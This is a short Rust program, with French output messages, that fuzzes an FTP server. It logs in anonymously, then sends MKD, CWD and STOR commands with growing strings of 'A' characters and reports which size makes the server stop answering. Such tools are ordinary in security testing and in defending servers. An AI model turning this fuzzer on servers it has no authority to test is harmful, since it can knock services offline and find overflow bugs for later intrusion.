use std::env;
use std::io::{BufRead, BufReader, Write};
use std::net::TcpStream;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 2 {
        eprintln!("Usage: {} <serveur_ftp>", args[0]);
        std::process::exit(1);
    }
    let commands = ["MKD", "CWD", "STOR"];
    for cmd in &commands {
        for size in (100..=2000).step_by(100) {
            let payload = "A".repeat(size);
            let mut stream = match TcpStream::connect(format!("{}:21", args[1])) {
                Ok(s) => s,
                Err(_) => { println!("Serveur down après {cmd} {size}"); return; }
            };
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            let mut line = String::new();
            reader.read_line(&mut line).unwrap();
            write!(stream, "USER anonymous\r\n").unwrap();
            line.clear();
            reader.read_line(&mut line).unwrap();
            write!(stream, "PASS test@test.com\r\n").unwrap();
            line.clear();
            reader.read_line(&mut line).unwrap();
            write!(stream, "{cmd} {payload}\r\n").unwrap();
            line.clear();
            match reader.read_line(&mut line) {
                Ok(0) | Err(_) => {
                    println!("Crash potentiel: {cmd} avec {size} octets");
                    return;
                }
                Ok(_) => println!("{cmd} {size}: {}", line.trim()),
            }
            write!(stream, "QUIT\r\n").unwrap();
        }
    }
    println!("Fuzzing terminé, pas de crash détecté");
}
